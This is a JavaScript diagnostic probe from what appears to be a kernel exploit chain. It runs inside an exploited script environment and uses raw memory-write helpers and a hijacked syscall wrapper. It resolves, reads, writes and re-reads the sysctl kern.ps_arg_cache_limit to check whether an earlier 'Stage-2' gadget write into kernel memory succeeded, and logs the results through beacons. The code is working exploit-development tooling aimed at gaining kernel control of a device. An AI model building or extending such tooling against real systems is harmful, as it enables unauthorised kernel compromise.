// DIAGNOSTIC (non-destructive): isolate the sysctl read-back used by dce_f7stage2. Stage-2 read
// kern.ps_arg_cache_limit as 0x0 for BOTH pre and post — but its default should be nonzero, so the
// read path may be broken (making the write verdict meaningless). This probe does NOT touch the kernel
// gadget: it (1) name2oids the OID, (2) reads it, (3) writes a known value via the LEGIT RD+WR sysctl,
// (4) reads again. If read2==newval => read-back + this writable global both work (so Stage-2's 0x0 was
// the real default and the gadget-write simply missed). If read stays 0 => the read-back is broken and
// must be fixed before trusting Stage-2. Also dumps the resolved MIB + all __sysctl return codes.
// Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS___SYSCTL = 0xca;
const NAME = 'kern.ps_arg_cache_limit';
const NEWVAL = 0x00000000cafe1234n;
let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const n2o = malloc(8); write32(n2o + 0, 0); write32(n2o + 4, 3);   // {CTL_SYSCTL, NAME2OID}
  const namestr = malloc(NAME.length + 1);
  for (let i = 0; i < NAME.length; i++) write8(namestr + i, NAME.charCodeAt(i));
  write8(namestr + NAME.length, 0);

  const mib = malloc(32); for (let i = 0; i < 32; i += 8) write64(mib + i, 0n);
  const miblen = malloc(8); write64(miblen, 32n);

  const v1 = malloc(16); write64(v1, 0n); write64(v1 + 8, 0n);
  const l1 = malloc(8); write64(l1, 8n);
  const nv = malloc(8); write64(nv, NEWVAL);
  const v2 = malloc(16); write64(v2, 0n); write64(v2 + 8, 0n);
  const l2 = malloc(8); write64(l2, 8n);

  st = {
    backing, mib_off: mib - backing, miblen_off: miblen - backing,
    v1_off: v1 - backing, l1_off: l1 - backing, v2_off: v2 - backing, l2_off: l2 - backing,
  };

  const resolve = poc_syscall(SYS___SYSCTL, [n2o, 2, mib, miblen, namestr, NAME.length]);
  const read1 = poc_syscall(SYS___SYSCTL, [mib, 2, v1, l1, 0, 0]);
  const wr = poc_syscall(SYS___SYSCTL, [mib, 2, 0, 0, nv, 8]);
  const read2 = poc_syscall(SYS___SYSCTL, [mib, 2, v2, l2, 0, 0]);
  // slots: 0 getpid, 1 resolve, 2 read1, 3 wr, 4 read2
  st.resolve = 1; st.read1 = 2; st.wr = 3; st.read2 = 4;
  return [resolve, read1, wr, read2];
}

function poc_main() {
  if (!st) { beacon('SCRW', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  const mib0 = stage_view.getInt32(st.mib_off, true), mib1 = stage_view.getInt32(st.mib_off + 4, true);
  const miblen = q(st.miblen_off);
  beacon('SCRW', `resolve=${slot(st.resolve)} mib=[${mib0},${mib1}] miblen=0x${miblen.toString(16)}`);
  flush_beacons();
  beacon('SCRW', `read1=${slot(st.read1)} v1=0x${q(st.v1_off).toString(16)} oldlen1=0x${q(st.l1_off).toString(16)}`);
  flush_beacons();
  beacon('SCRW', `write=${slot(st.wr)} newval=0x${NEWVAL.toString(16)} read2=${slot(st.read2)} v2=0x${q(st.v2_off).toString(16)} oldlen2=0x${q(st.l2_off).toString(16)}`);
  flush_beacons();
  let v;
  if (slot(st.resolve) !== 0) v = 'name2oid FAILED — read path unusable; the Stage-2 read-back cannot be trusted. Fix the name/MIB.';
  else if (q(st.v2_off) === NEWVAL) v = `READ-BACK WORKS: legit sysctl write->read round-trips (v1=0x${q(st.v1_off).toString(16)} default). So Stage-2 pre=0x0 was real and the GADGET write MISSED (reclaim/offset), not a read bug.`;
  else v = `READ-BACK BROKEN or global not writable this way: v1=0x${q(st.v1_off).toString(16)} v2=0x${q(st.v2_off).toString(16)} (expected 0x${NEWVAL.toString(16)}). Stage-2 verdict was unreliable; pick a different read-back target.`;
  beacon('SCRW', `VERDICT ${v}`);
  flush_beacons();
}
